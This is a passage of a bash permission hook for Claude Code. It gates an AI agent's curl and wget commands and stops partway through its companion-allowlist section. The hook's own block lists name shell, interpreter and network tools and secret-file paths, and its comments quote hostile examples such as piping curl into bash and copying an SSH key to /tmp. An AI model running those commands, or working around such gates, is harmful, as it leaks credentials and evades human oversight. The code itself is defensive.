#!/usr/bin/env bash
# PreToolUse(Bash) hook: sole permission authority for curl/wget.
#
# curl/wget are NOT in the static `ask` list (an explicit ask rule would override
# this hook's `allow`). Instead this hook decides:
#   * curl/wget that targets ONLY localhost, with no file writes, whose only
#     companions are read-only commands               -> allow (no prompt)
#   * curl (not wget) to ANY host when it is a pure read-only probe: GET/HEAD
#     only, no data/upload/auth/cookie flags, no env expansion anywhere, no
#     substitutions, plus all the shared gates above  -> allow (no prompt)
#   * a CLEAR risk -> ask: a secret path; fetched bytes FEEDING a shell,
#     interpreter or network tool (a pipe stage after curl or after a `$(curl)`
#     placeholder, an xargs that runs anything but a formatter, a file curl wrote
#     and an interpreter then names, an inline python/node script that fails its
#     scan while curl feeds it); data, credentials, cookies, secret-named env, a
#     substituted value or rerouting sent to a non-localhost host; env hijack
#     (PATH, LD_*...); an unparseable command whose raw text shows one of these
#   * anything else it cannot vouch for -> no opinion, so Claude Code's normal
#     flow decides (the auto mode classifier, or a prompt in default mode): local
#     writes, wget downloads, unknown companions like `npm test`, remote non-GET
#     methods, unresolvable hosts, an interpreter that merely shares the line
#     (`node dev-server & sleep 4; curl localhost/...`), a heredoc the lexer
#     cannot follow. Changed 2026-09-15 (writes, wget, unknown companions) and
#     2026-11-08 (interpreter companions and lexer failures): these used to ask,
#     and a hook `ask` vetoes the classifier, so routine work prompted every
#     time -- a 60-day audit found 73 asks of which 65 were false and approved.
#   * commands that don't INVOKE curl/wget             -> no opinion
# Deny rules still win over this hook's `ask`. Deferring never exits early: every
# clear-risk gate still runs after an earlier check has deferred, and a deferred
# command can never reach `allow`.
#
# Engages ONLY when curl/wget is at command position, not when "curl"/"wget"
# appears inside a path, filename, or string (`cat foo-curl.sh`, `grep curl f`).
# Command position includes loop/conditional bodies (`... ; do curl ...`).
#
# Design: a hook `allow` bypasses deny rules, so companions are checked against an
# ALLOWLIST (read-only tools / read-only git / read-only sed/awk), not a denylist
# — an interpreter or arbitrary executable next to the curl fails the check and
# asks. Quote handling: word/redirect checks use a both-quotes-stripped copy
# (noq); substitution checks strip only single quotes (nosq), since $()/`` stay
# live in double quotes; URLs are recovered from the raw command (section 5),
# because quoting a URL would otherwise erase the target entirely.

cmd="$(jq -r '.tool_input.command // empty')"
[ -z "$cmd" ] && exit 0
printf '%s' "$cmd" | grep -Eq '(^|[;&|(`]|(^|[[:space:]])(do|then|else|if|elif|while|until)[[:space:]])[[:space:]]*([A-Za-z_][A-Za-z0-9_]*=[^[:space:]]*[[:space:]]+)*(curl|wget)([[:space:]]|$)' || exit 0   # curl/wget at command position (VAR= prefixes engage too; section 4 asks on them)

emit() { printf '%s' "{\"hookSpecificOutput\":{\"hookEventName\":\"PreToolUse\",\"permissionDecision\":\"$1\",\"permissionDecisionReason\":\"$2\"}}"; exit 0; }
ASK="curl/wget command could not be parsed safely - confirm before running."
ASK_EXEC="curl/wget command feeds a shell, interpreter or network tool, or hijacks the environment - confirm before running."
ASK_OUT="curl may send data, credentials, cookies, env values or a substituted value to a non-localhost host, or reroute the request - confirm before running."
ASK_SECRET="curl/wget command references a secret path - confirm before running."

# (0) defer = "cannot vouch, but not a clear risk". soft() only records it, so the
# remaining risk gates still run; finish() then exits silently instead of allowing.
defer=0
soft() { defer=1; }
finish() { [ "$defer" -eq 1 ] && exit 0; emit allow "$1"; }
# Programs that execute their input or ship bytes elsewhere. As a companion, or as
# the consumer of a substitution, they are a clear risk rather than a deferral.
interp=" sh bash zsh dash ksh fish csh tcsh eval exec source . command builtin env sudo doas nohup xargs python python2 python3 perl ruby php node nodejs deno bun osascript nc ncat netcat socat ssh scp sftp rsync telnet ftp openssl "
is_interp() { case "$interp" in *" $1 "*) return 0 ;; esac; return 1; }
# Read-only companions (section 4 allowlist). Also used to judge what xargs runs.
roset=" bat base64 basename cat cd cksum column comm cmp cut date df diff dirname du echo egrep false fgrep file grep head hexdump jq ls md5sum nl od pbcopy printenv printf pwd readlink realpath rev rg seq sha256sum shasum sleep sort stat strings tac tail test [ [[ : tr tree true type uniq wc which xxd "
# xargs runs whatever command word follows its options, with the piped bytes as
# ARGUMENTS. After a curl those bytes are remote-controlled, so even a reader
# like `xargs cat` would open whatever paths the response names; only commands
# that treat their arguments as data, never as paths or programs, are safe
# (`xargs -I{} printf` is a formatter). Returns 0 when the command word is NOT
# in that set (= treat as an interpreter). Options are skipped as whole tokens,
# plus `{}` and a bare number (the separated forms of -I / -n).
xargs_safe=" printf echo basename dirname test [ seq true false : "
xargs_risky() {
  local tok w=""
  for tok in $1; do
    case "$tok" in xargs|-*|'{}'|[0-9]*) continue ;; *) w=${tok##*/}; break ;; esac
  done
  [ -z "$w" ] && return 0                                   # no command word: `xargs` alone runs echo on unknown input
  case "$xargs_safe" in *" $w "*) return 1 ;; esac
  return 0
}
# exec / spawn / native / thread escapes
nd='child_process|execSync|execFileSync|spawnSync|worker_threads|cluster|inspector|dlopen|process\.binding|vm\.|node:'
# fs writers reachable through the whitelisted require("fs")
nd="$nd"'|writeFile|appendFile|createWriteStream|writeSync|writev|unlink|rmdir|rmSync|\.rm[[:space:]]*\(|mkdir|mkdtemp|rename|copyFile|cpSync|truncate|chmod|chown|symlink|linkSync|\.link[[:space:]]*\(|utimes|openSync|\.open[[:space:]]*\(|\.write[[:space:]]*\('
# network without a require: global fetch is the exfil channel that matters most
nd="$nd"'|fetch[[:space:]]*\(|XMLHttpRequest|WebSocket|navigator|Deno|Bun\.'
# dynamic evaluation and the classic constructor/prototype escapes
nd="$nd"'|eval[[:space:]]*\(|new[[:space:]]+Function|Function[[:space:]]*\(|constructor|__proto__|globalThis|global\[|Reflect|Proxy|WebAssembly|atob|import[[:space:]]*\(|require[[:space:]]*\.|module[[:space:]]*\.|exports'
# process.* at all: env is a secret channel, and exit/binding/dlopen live there.
# Whitespace-tolerant because `flat` has turned the script's newlines into spaces,
# so `process\n.cwd()` arrives here as `process .cwd()`.
nd="$nd"'|process[[:space:]]*[.[]'
# Judges the inline node scripts that curl feeds. Returns 0 (= risky, ask) unless
# every one is a single-quoted `node -e '...'` whose own text is clean. Reading
# the pipe needs `process.stdin`, so stdin, stdout.write, exit and argv are
# erased first; every other process.* (env above all) still counts. Only ever
# turns an ask into a deferral, never into an allow. Added 2026-12-31: an audit
# found 16 of 36 asks were `curl api | node -e '<JSON.parse of stdin>'`.
node_script_risky() {
  local rest="$cmd" all="" left="" one re req ok pats
  re="(^|[^[:alnum:]_./-])(node|nodejs)[[:space:]]+(-e|-p|--eval|--print)[[:space:]]+'([^']*)'"
  while [[ $rest =~ $re ]]; do
    one=${BASH_REMATCH[0]}
    all="$all ${BASH_REMATCH[4]}"
    left="$left${rest%%"$one"*} "
    rest=${rest#*"$one"}
  done
  left="$left$rest"
  [ -z "$all" ] && return 0
  # With the scripts cut out, any other interpreter behind a pipe is a risk:
  # `curl x | node -e 'a;b' | sh`. Section 4a cannot see that one, because the
  # script's own `;` splits its pipeline.
  pats=$(printf '%s' "$interp" | sed -E 's/^ +| +$//g; s/ +/|/g; s/\./\\./g')
  printf '%s' "$left" | tr '\n' ' ' | grep -Eq "\|[[:space:]]*([A-Za-z_][A-Za-z0-9_]*=[^[:space:]]*[[:space:]]+)*($pats)([^[:alnum:]_.-]|$)" && return 0
  printf '%s' "$left" | tr '\n' ' ' | grep -Eq '(^|[^[:alnum:]_./-])(node|nodejs)[[:space:]]+(-[^|;&]*)?(-e|-p|--eval|--print)([[:space:]]|=)|\|[[:space:]]*(node|nodejs)([[:space:]]|$)' && return 0
  all=$(printf '%s' "$all" | tr '\n' ' ' | sed -E 's/process\.(stdin|stdout\.write|exit|argv)([^[:alnum:]_])/ \2/g')
  req=$(printf '%s' "$all" | grep -oE 'require[[:space:]]*\(' | wc -l | tr -d ' ')
  ok=$(printf '%s' "$all" | grep -oE "require[[:space:]]*\([[:space:]]*\"(fs|path|url|querystring|util|buffer|crypto|string_decoder|zlib)\"[[:space:]]*\)" | wc -l | tr -d ' ')
  [ "$req" -ne "$ok" ] && return 0
  printf '%s' "$all" | grep -Eq "$nd" && return 0
  return 1
}
# Textual risk scan for commands the lexer cannot follow (heredocs, $'..',
# $((..)), backticks). Structure is unknown there, so the hook can never vouch
# (soft), but it should still ASK when the raw text shows a clear risk: fetched
# bytes piped into an interpreter, a curl substitution, data/auth/cookie/cert/
# proxy/config flags, or credential-looking words. Anything else defers to the
# normal flow. Until 2026-11-08 every unparseable command asked, and a 60-day
# audit showed 28 such asks, every one approved: heredoc scripts that merely
# contained the word curl, and `python3 - <<EOF` readers of a downloaded file.
rawrisk() {
  local ipat cspans subs_risky
  ipat=$(printf '%s' "$interp" | sed -E 's/^ +| +$//g; s/ +/|/g; s/\./\\./g; s/\|xargs\|/|/')
  # curl spans: from each curl/wget word to the end of its line or the next
  # ;|&. Flag scans run on these only; run on the whole text, `tr -d`, `grep -c`
  # and `sed -E` in the surrounding script read as curl data/cookie/cert flags.
  cspans=$(printf '%s' "$cmd" | grep -oE '(^|[[:space:];&|(])(curl|wget)([[:space:]][^|;&]*)?')
  if printf '%s' "$cmd" | grep -Eq "(curl|wget)[^|;&]*\|[[:space:]]*($ipat)([^[:alnum:]_.-]|$)"; then
    # A clean `node -e '...'` reader defers; everything else asks.
    node_script_risky && emit ask "$ASK_EXEC"
  fi
  # xargs after a curl pipe is judged by the command it runs.
  while IFS= read -r xs; do
    [ -n "$xs" ] && xargs_risky "$xs" && emit ask "$ASK_EXEC"
  done <<< "$(printf '%s' "$cmd" | grep -oE '(curl|wget)[^|;&]*\|[[:space:]]*xargs[^|;&]*' | sed -E 's/^.*\|[[:space:]]*xargs/xargs/')"
  # `$(curl ...)` is only a risk when its consumer is not inert; the inert
  # consumers (assignment, echo/printf with any leading text, a test) are erased
  # before the scan. The curl|interp check above already ran, so erasing
  # `echo "label $(curl` cannot hide a `| sh` inside the body.
  subs_risky=$(printf '%s' "$cmd" \
    | sed -E 's/[A-Za-z_][A-Za-z0-9_]*=\$\((curl|wget)/ /g; s/(echo|printf|test|\[\[?)[[:space:]]+([^;|&$]|\$[A-Za-z0-9_]+)*\$\((curl|wget)/ /g')
  printf '%s' "$subs_risky" | grep -Eq '\$\([[:space:]]*(curl|wget)([[:space:]]|$)|`[[:space:]]*(curl|wget)([[:space:]]|$)' && emit ask "$ASK_EXEC"
  printf '%s' "$cspans" | grep -Eq '(^|[[:space:]])(--data[a-z-]*|--form[a-z-]*|--json|--upload-file|--user|--oauth2-bearer|--netrc[a-z-]*|--aws-sigv4|--cert|--key|--cookie|--cookie-jar|--proxy|--preproxy|--connect-to|--resolve|--config|--variable|--expand-[a-z-]+)([[:space:]]|=|$)' && emit ask "$ASK_OUT"
  printf '%s' "$cspans" | grep -Eq '(^|[[:space:]])-[A-Za-z]*[dFuTKbcEx]([A-Za-z]*)?([[:space:]]|$)' && emit ask "$ASK_OUT"
  printf '%s' "$cspans" | grep -Eq '(^|[[:space:]])(-H|--header)([[:space:]]*=?[[:space:]]*)@' && emit ask "$ASK_OUT"
  printf '%s' "$cspans" | grep -Eiq 'authorization[: ]|x-api-key|api[-_]?key=|access_token=|client_secret=|bearer |cookie[: =]' && emit ask "$ASK_OUT"
  return 0
}
# Variables a child process reads to decide what to run, load or where to connect.
hijack() {
  case "$1" in
    PATH|IFS|ENV|BASH_ENV|CDPATH|GLOBIGNORE|PS4|PROMPT_COMMAND|HISTFILE|HOME|SHELL|TMPDIR|LD_*|DYLD_*|BASH_*|GIT_*|XDG_*|CURL_*|SSL_*|NODE_*|PYTHON*|*[Pp][Rr][Oo][Xx][Yy]*) return 0 ;;
  esac
  return 1
}

# Secret-path regex, mirrored from deny-secret-access.sh. Used twice: by the node
# scan (4b) and by the scratch-write gate (3), which must re-run it because a hook
# `allow` bypasses deny rules — `cat ~/.ssh/id_rsa > /tmp/leak` would otherwise be
# laundered through the scratch allowance.
secret='(\.env([^[:alnum:].]|$)|\.env\.[A-Za-z0-9_.-]+|\.ssh([^[:alnum:].]|$)|\.aws([^[:alnum:].]|$)|\.gnupg([^[:alnum:].]|$)|\.azure([^[:alnum:].]|$)|\.kube([^[:alnum:].]|$)|\.config/gcloud|(^|/)secrets/|id_(rsa|dsa|ecdsa|ed25519)([^[:alnum:]]|$)|\.pem([^[:alnum:]]|$)|\.key([^[:alnum:]]|$)|\.p12([^[:alnum:]]|$)|\.pfx([^[:alnum:]]|$)|\.keystore([^[:alnum:]]|$)|\.netrc([^[:alnum:]]|$)|\.git-credentials|\.docker/config\.json|service-account[A-Za-z0-9_.-]*\.json|(^|[/[:space:]])credentials([[:space:];|&]|$)|\.secret([^[:alnum:]]|$))'

# A scratch path is a write target safe enough to vouch for without a prompt:
# an allowlisted root (/tmp), at least one component BELOW that root, fully
# literal, and free of traversal. Mirrors the destructive-path rule in the
# security-and-hardening skill: allowlisted root + minimum depth + no traversal.
# Anything dynamic ($, backtick), globbed, or `~`-relative is refused, because the
# path this hook vets must be the path the shell actually writes.
is_scratch() {
  case "$1" in
    /tmp/?*|/private/tmp/?*) ;;
    *) return 1 ;;
  esac
  case "$1" in
    *..*) return 1 ;;                       # traversal, incl. `/tmp/x/../../etc/hosts`
    */) return 1 ;;                         # a directory is not a write target
    *'$'*|*'`'*|*'~'*) return 1 ;;          # not literal -> cannot be vetted
    *'*'*|*'?'*|*'['*|*']'*|*'{'*|*'}'*) return 1 ;;   # glob / brace expansion
    *'\'*|*'"'*|*"'"*) return 1 ;;          # leftover quoting or escapes
  esac
  return 0
}

# Quote stripping must span NEWLINES, because a quoted argument may be multi-line
# (an inline node/awk script routinely is) and sed matches one line at a time. A
# line-at-a-time strip leaves the script's own text in the skeleton, where `x=>x`
# reads as a redirect and JS tokens read as programs — a false ask. Newlines are
# swapped for \001 so one sed sees the whole command, then swapped back; a shell
# newline still separates segments in the read loops below, exactly as before.
strip() { printf '%s' "$ucmd" | tr '\n' '\001' | sed -E "$1" | tr '\001' '\n'; }

# A quoted WRITE TARGET is unquoted before any stripping, because the strip below
# deletes a quoted span whole: `> "/tmp/a.css"` would otherwise reach section 3 as
# a bare `>` with the path erased, and an unvettable target can only ask. Only a
# whole quoted token directly after `>`/`>>`/`-o`/`--output` is unquoted.
#
# GUARD: skipped entirely when any quoted span itself contains `>`. sed has no
# notion of which quote opened a span, so `grep '>' > '/etc/hosts'` would pair the
# grep pattern's `>` with the NEXT quote and swallow the real redirect into a
# quoted blob — the write would vanish before section 3 ever saw it. With no `>`
# inside quotes, every `>` is a real operator and the pairing is unambiguous.
# Such commands keep today's behaviour: the target stays erased, so they ask.
#
# The `-o` form additionally requires an absolute path, so companion flags that
# take a quoted non-path value (`grep -o '<div>'`) are never rewritten.
#
# Unquoting cannot smuggle anything past the later checks: a `;`/`|` freed from the
# path splits a new segment that must clear the companion allowlist, a freed `>`
# leaves a dangling redirect, and a freed `$(` is still lifted and vetted by section 1.
q="'"
ucmd="$cmd"
if ! printf '%s' "$cmd" | tr '\n' '\001' | grep -oE "'[^']*'|\"[^\"]*\"" | grep -q '>'; then
  ucmd=$(printf '%s' "$cmd" | tr '\n' '\001' \
    | sed -E "s/(>>?[[:space:]]*)\"([^\"]*)\"/\1\2/g; s/(>>?[[:space:]]*)$q([^$q]*)$q/\1\2/g" \
    | sed -E "s/((^|[^[:alnum:]_])(-o|--output)[[:space:]]+)\"(\/[^\"]*)\"/\1\4/g; s/((^|[^[:alnum:]_])(-o|--output)[[:space:]]+)$q(\/[^$q]*)$q/\1\4/g" \
    | tr '\001' '\n')
fi
noq=$(strip "s/'[^']*'//g; s/\"[^\"]*\"//g")
nosq=$(strip "s/'[^']*'//g")

# (1) no backticks; then a quote-aware lexer lifts out every $(...) substitution.
# The old rule asked on any substitution that was not a curl call, so a read-only
# extractor like `echo "$(echo "$t" | grep -o '<h1>[^<]*' | cut -c1-40)"` prompted.
# Worse, the quote strip above HID substitutions inside double quotes, so
# `echo "$(curl localhost | bash)"` was never vetted at all. Now each body is
# appended to noq as its own segments, so sections 2-5 judge it exactly like a
# top-level pipeline, and its parent keeps only a `$(firstword)` placeholder.
# The output must land somewhere inert: an assignment, echo/printf, a for list, a
# test, or a curl/wget argument. At command position it would RUN, so it asks.
# Anything the lexer cannot follow exactly asks: heredocs (a `)` inside would end
# the body early), $'..', $((..)), unbalanced quotes or parens. Comments are
# skipped to end of line, as the shell does, so a `)` inside one is inert. Any
# other consumer defers, except command position or a shell/interpreter: ask.
printf '%s' "$nosq" | grep -q '`' && { soft; rawrisk; }   # backtick bodies are never lifted: cannot vouch, ask only on textual risk
LEX='
function reset(k) { hc[k] = 0; first[k] = ""; word[k] = ""; ws[k] = 1 }
BEGIN { RS = sprintf("%c", 2); NL = sprintf("%c", 1); US = sprintf("%c", 3); SQ = sprintf("%c", 39) }
{
  s = $0; n = length(s); d = 0; bad = 0; insq = 0; out = ""
  dq[0] = 0; buf[0] = ""; par[0] = 0; reset(0)
  for (i = 1; i <= n; i++) {
    c = substr(s, i, 1)
    if (insq) { buf[d] = buf[d] c; word[d] = word[d] c; if (c == SQ) insq = 0; continue }
    if (c == "\\") { c = c substr(s, ++i, 1); buf[d] = buf[d] c; word[d] = word[d] c; ws[d] = 0; continue }
    if (c == SQ && !dq[d]) {
      if (substr(s, i - 1, 1) == "$") bad = 1
      insq = 1; buf[d] = buf[d] c; word[d] = word[d] c; ws[d] = 0; continue
    }
    if (c == "\"") { dq[d] = !dq[d]; buf[d] = buf[d] c; word[d] = word[d] c; ws[d] = 0; continue }
    if (c == "$" && substr(s, i + 1, 1) == "(") {
      if (substr(s, i + 2, 1) == "(") bad = 1
      if (hc[d]) k = first[d]; else if (word[d] ~ /^[A-Za-z_][A-Za-z0-9_]*=$/) k = "="; else k = "!"
      d++; dq[d] = 0; buf[d] = ""; par[d] = 0; con[d] = k; reset(d); i++; continue
    }
    if (!dq[d]) {
      if (c == "#" && ws[d]) { while (i < n && substr(s, i + 1, 1) != NL) i++; continue }
      if (c == "<" && substr(s, i + 1, 2) == "<<") { buf[d] = buf[d] "<<<"; word[d] = word[d] "<<<"; ws[d] = 0; i += 2; continue }
      if (c == "<" && substr(s, i + 1, 1) == "<") bad = 1
      if (c == "(") { par[d]++; buf[d] = buf[d] c; reset(d); continue }
      if (c == ")") {
        if (par[d] > 0) { par[d]--; buf[d] = buf[d] c; reset(d); continue }
        if (d == 0) { bad = 1; continue }
        fw = buf[d]; sub("^[ \t" NL "]+", "", fw)
        if (match(fw, "^[^ \t;&|()<>$\\\\\"" SQ NL "]+")) fw = substr(fw, 1, RLENGTH); else fw = ""
        out = out RS con[d] US buf[d]
        d--; c = "$(" fw ")"; buf[d] = buf[d] c; word[d] = word[d] c; ws[d] = 0; continue
      }
      if (c == ";" || c == "&" || c == "|" || c == NL) { buf[d] = buf[d] c; reset(d); continue }
      if (c == " " || c == "\t") {
        if (!hc[d] && word[d] != "" && word[d] !~ /^(do|then|else|if|elif|while|until|!|time)$/ && word[d] !~ /^[A-Za-z_][A-Za-z0-9_]*=/) { hc[d] = 1; first[d] = word[d] }
        word[d] = ""; ws[d] = 1; buf[d] = buf[d] c; continue
      }
    }
    buf[d] = buf[d] c; word[d] = word[d] c; ws[d] = 0
  }
  if (insq || d > 0 || dq[0] || par[0]) bad = 1
  printf "%s%s%s%s", (bad ? "BAD" : "OK"), RS, buf[0], out
}'
lexed=$(printf '%s' "$ucmd" | tr '\n' '\001' | awk "$LEX")
# A failed lex used to ask outright. Now it defers (never allow) and asks only on
# textual risk; every later gate still runs on the best-effort segmentation and
# can only add asks, never an allow (finish() exits silently once deferred).
lex_ok=1
[ "${lexed%%$'\002'*}" = OK ] || { lex_ok=0; soft; rawrisk; }
lexed=${lexed#*$'\002'}
masked=${lexed%%$'\002'*}
subs=${lexed#"$masked"}
unq() { printf '%s' "$1" | sed -E "s/'[^']*'//g; s/\"[^\"]*\"//g" | tr '\001' '\n'; }
noq=$(unq "$masked")
frames="$masked"                     # one line per frame, quotes paired exactly (sed/awk scan)
total_subs=0
argsubs=0
if [ -n "$subs" ]; then
  while IFS=$'\003' read -r -d $'\002' use body; do
    total_subs=$((total_subs + 1))
    case "$use" in
      =|echo|printf|for|test|\[|\[\[) ;;
      curl|wget) argsubs=$((argsubs + 1)) ;;          # a value flowing INTO a request (section 6)
      *) [ "$use" = "!" ] && emit ask "$ASK_EXEC"
         # xargs as the consumer is judged in 4a by the command it runs
         # (`xargs -I{} printf ... "$(grep ...)"` is a formatter); any other
         # interpreter consuming a substitution asks.
         [ "${use##*/}" != xargs ] && is_interp "${use##*/}" && emit ask "$ASK_EXEC"
         soft ;;
    esac
    noq="$noq"$'\n'"$(unq "$body")"
    frames="$frames"$'\n'"$body"
  done <<< "${subs#$'\002'}"$'\002'
fi

# (2) split the command into segments ONCE. Read-only git is neutralized to a
# single GITRO token first so its subcommand words can't look like programs.
# Leading shell keywords are peeled so loop/conditional bodies are judged by the
# command they actually run (`do curl ...` -> `curl ...`).
gitro='status|log|diff|show|branch|blame|remote|tag|reflog|describe|rev-parse|ls-files|ls-tree|ls-remote|shortlog|fetch|whatchanged|cat-file|for-each-ref|name-rev|merge-base|symbolic-ref|rev-list|grep|var|version|help'
norm=$(printf '%s' "$noq" | sed -E "s/(^|[^[:alnum:]_])git([[:space:]]+(-p|-P|--no-pager|--paginate|--no-optional-locks))*[[:space:]]+($gitro)([^[:alnum:]_]|\$)/\1 GITRO /g")
forsplit=$(printf '%s' "$norm" | sed -E 's/[12]?>>?[[:space:]]*\/dev\/null//g; s/[0-9]*>&[0-9-]+//g; s/&>[[:space:]]*\/dev\/null//g; s/[0-9]*<[[:space:]]*[^[:space:];&|]+//g' | tr -d '(){}')
segs=$(printf '%s' "$forsplit" | awk '{ gsub(/[;&|]/, "\n"); print }')

# Peel leading shell keywords off one segment; prints the remaining command (or
# nothing when the segment executes no command of its own, e.g. `done`, `fi`).
peel() {
  local s
  s=$(printf '%s' "$1" | sed -E 's/^[[:space:]]+//; s/[[:space:]]+$//')
  while [ -n "$s" ]; do
    case "${s%%[[:space:]]*}" in
      for|done|fi|esac|in) s=""; break ;;                 # executes nothing
      do|then|else|while|until|if|elif)                   # precedes a command -> peel
        rest=${s#*[[:space:]]}
        [ "$rest" = "$s" ] && { s=""; break; }
        s=$(printf '%s' "$rest" | sed -E 's/^[[:space:]]+//'); continue ;;
      *) break ;;
    esac
  done
  printf '%s' "$s"
}

# curl-only segments, so a companion's flags (grep -o, sort -o, ls -T...) can
# never trip curl's own write-flag / short-cluster checks below.
cnoq=""
while IFS= read -r seg; do
  seg=$(peel "$seg")
  [ -z "$seg" ] && continue
  seg=$(printf '%s' "$seg" | sed -E 's/^([A-Za-z_][A-Za-z0-9_]*=[^[:space:]]*[[:space:]]+)+//')   # see through VAR= prefixes
  prog=${seg%%[[:space:]]*}; prog=${prog##*/}
  [ "$prog" = "curl" ] && cnoq="$cnoq $seg"
done <<< "$segs"

# (2b) curl file-writing flags that aren't /dev/null. The cluster check also
# catches glued short forms (-sO, -sJ, -sT, -sK) that word-boundary regexes miss.
# -K/--config pulls options from a file the hook cannot see (data, upload, proxy,
# output), so it is opaque and asks. -T uploads, which is only a risk off
# localhost and is judged in section 6. The rest write local files: defer.
printf '%s' "$cnoq" | grep -Eq '(^|[[:space:]])(-K|--config)([[:space:]]|=|$)|(^|[[:space:]])-[A-Za-z]*K' && emit ask "$ASK"
printf '%s' "$cnoq" | grep -Eq '(^|[[:space:]])(-O|--remote-name|--remote-header-name|-J|--output-dir|--trace|--trace-ascii|--libcurl|--etag-save)([[:space:]]|=|$)|(^|[[:space:]])-[A-Za-z]*[OJ]' && soft
tmpwrite=0                           # set when a vetted scratch write is present
for arg in $(printf '%s' "$cnoq" | grep -oE '(-o|--output)[[:space:]]+[^[:space:]]+' | sed -E 's/^(-o|--output)[[:space:]]+//'); do
  [ "$arg" = "/dev/null" ] && continue
  is_scratch "$arg" || soft
  tmpwrite=1                         # localhost-only from here; section 6 re-asks for remote
done
# -D/--dump-header writes a file only when its target IS a file. `-` means stdout,
# so `curl -D- -o /dev/null URL` (the standard header probe) is a read. The flag is
# matched by value instead, glued or separated; any other target still asks. An
# arg-taking short option consumes the rest of its cluster, so `-sD-` -> value `-`.
dumps=$(printf '%s' "$cnoq" | grep -oE '(^|[[:space:]])(-[A-Za-z]*D|--dump-header)[[:space:]]*=?[[:space:]]*[^[:space:]]*')
if [ -n "$dumps" ]; then
  while IFS= read -r d; do
    [ -z "$d" ] && continue
    val=$(printf '%s' "$d" | sed -E 's/^[[:space:]]*(-[A-Za-z]*D|--dump-header)[[:space:]]*=?[[:space:]]*//')
    case "$val" in
      -|/dev/null) ;;
      *) soft ;;
    esac
  done <<< "$dumps"
fi
# wget writes files by default; only an explicit -O /dev/null probe is a read.
if printf '%s' "$cmd" | grep -Eq '(^|[;&|(]|(^|[[:space:]])(do|then|else|if|elif|while|until)[[:space:]])[[:space:]]*wget([[:space:]]|$)'; then
  printf '%s' "$noq" | grep -Eq '(^|[[:space:]])(-[A-Za-z]*O|--output-document)[[:space:]]*=?[[:space:]]*/dev/null([[:space:]]|$)' || soft
fi

# (3) shell redirection. /dev/null and fd dups are erased as before; every
# redirect that survives must name a scratch path (see is_scratch). Saving a
# localhost response to /tmp is the normal way to inspect a compiled asset, and
# refusing it pushed a read-only investigation into a prompt every time.
sanitized=$(printf '%s' "$noq" | sed -E 's/[12]?>>?[[:space:]]*\/dev\/null//g; s/[0-9]*>&[0-9-]+//g; s/&>[[:space:]]*\/dev\/null//g')
if printf '%s' "$sanitized" | grep -q '>'; then
  # Targets stop at <>, so a path that swallowed a second operator leaves that
  # operator behind and trips the leftover check below instead of being vetted.
  targets=$(printf '%s' "$sanitized" | grep -oE '[0-9&]*>>?[[:space:]]*[^[:space:];&|<>]+' | sed -E 's/^[0-9&]*>>?[[:space:]]*//')
  [ -z "$targets" ] && soft                # a `>` with no vettable target
  while IFS= read -r t; do
    [ -z "$t" ] && continue
    [ "$t" = "/dev/null" ] && continue
    is_scratch "$t" || soft
  done <<< "$targets"
  # Every redirect must have been consumed above; a stray `>` means the parse
  # disagreed with the shell, and a parse we cannot trust cannot vouch for a write.
  printf '%s' "$sanitized" | sed -E 's/[0-9&]*>>?[[:space:]]*[^[:space:];&|<>]+//g' | grep -q '>' && soft
  tmpwrite=1
fi

# (3b) The companions allowed alongside curl include readers (cat, base64, xxd...),
# so `curl localhost >/dev/null; cat ~/.ssh/id_rsa` reaches the model's context
# through a hook `allow` that overrides deny-secret-access. Re-run that hook's own
# scan here, where this hook is the one granting the exemption. Unconditional, not
# gated on tmpwrite: printing a key is the same disclosure as writing one.
if printf '%s' "$cmd" | grep -Eq "$secret"; then
  # A jq program's `.key` field and code's `process.env.NAME` look like secret
  # files. Ask only if a match survives without them; otherwise defer.
  printf '%s' "$cmd" | tr '\n' ' ' | sed -E "s/(^|[[:space:]|;&(])jq([[:space:]]+-[A-Za-z]+)*[[:space:]]+'[^']*'/ jq /g; s/process\.env(\.[A-Za-z0-9_]+)?/ /g" \
    | grep -Eq "$secret" && emit ask "$ASK_SECRET"
  soft
fi

# (4) companion allowlist: every command-position program must be curl/wget, a
# read-only tool, GITRO, or one of the vetted readers handled case-by-case.
safe="${roset}curl wget GITRO "   # roset is defined near the top, beside is_interp
saw_sedawk=0
saw_node=0
saw_python=0
interp_segs=""                       # unvetted interpreter companions, judged by data flow in 4a
py_segs=""; node_segs=""             # vetted inline forms; 4a records whether curl feeds them
py_fed=0; node_fed=0
# Inline forms the 4b/4c scans can vet. Anything else is an unvetted interpreter.
py_inline() {
  printf '%s' "$1" | grep -Eq '^python[0-9.]*[[:space:]]+-m[[:space:]]+json\.tool([[:space:]]+--(indent|sort-keys|compact|no-ensure-ascii)([[:space:]]+[0-9]+)?)*[[:space:]]*$' && return 0
  printf '%s' "$1" | grep -Eq '(^|[[:space:]])-[A-Za-z]*c([[:space:]]|$)' || return 1
  printf '%s' "$1" | grep -Eq '(^|[[:space:]])-[A-Za-z]*[mi]|(^|[[:space:]])-([[:space:]]|$)|(^|[[:space:]])--' && return 1
  return 0
}
node_inline() {
  printf '%s' "$1" | grep -Eq '(^|[[:space:]])(-e|-p|--eval|--print)([[:space:]]|=|$)' || return 1
  printf '%s' "$1" | grep -Eq '(^|[[:space:]])(-r|--require|-i|--interactive|--input-type|--eval-file|--experimental[A-Za-z-]*|--allow-[A-Za-z-]*|--permission|--import)([[:space:]]|=|$)' && return 1
  return 0
}
numvars=" "                          # names assigned a bare integer in THIS command
while IFS= read -r seg; do
  seg=$(peel "$seg")
  [ -z "$seg" ] && continue
  prog=${seg%%[[:space:]]*}
  prog=${prog##*/}
  # A segment that is nothing but `NAME=<digits>` runs no command and cannot
  # carry a value anywhere else, so it is inert. Recording the name lets
  # section 5 resolve `localhost:$NAME` to a port it can actually see.
  nv=$(printf '%s' "$seg" | sed -nE 's/^([A-Za-z_][A-Za-z0-9_]*)=[0-9]+$/\1/p')
  if [ -n "$nv" ]; then
    case "$nv" in
      PATH|IFS|ENV|BASH_ENV|CDPATH|GLOBIGNORE|PS4|PROMPT_COMMAND|HISTFILE|LD_*|DYLD_*|BASH_*|GIT_*) emit ask "$ASK_EXEC" ;;
    esac
    numvars="$numvars$nv "
    continue
  fi
  # `NAME=$(...)` captures a substitution into a shell variable. Section 1 has
  # already lifted the body out and vetted it as its own segments. Parens were
  # stripped for splitting, so the capture reads as `NAME=$word` here, or `NAME=`
  # when the value was quoted. Nothing may follow on the segment:
  # `t=$(curl x) rm -rf y` runs rm, so a trailing word is a command and must ask.
  # The value can be arbitrary text, so names a child process reads stay blocked.
  cv=$(printf '%s' "$seg" | sed -nE 's/^([A-Za-z_][A-Za-z0-9_]*)=(\$[^[:space:]]*)?$/\1/p')
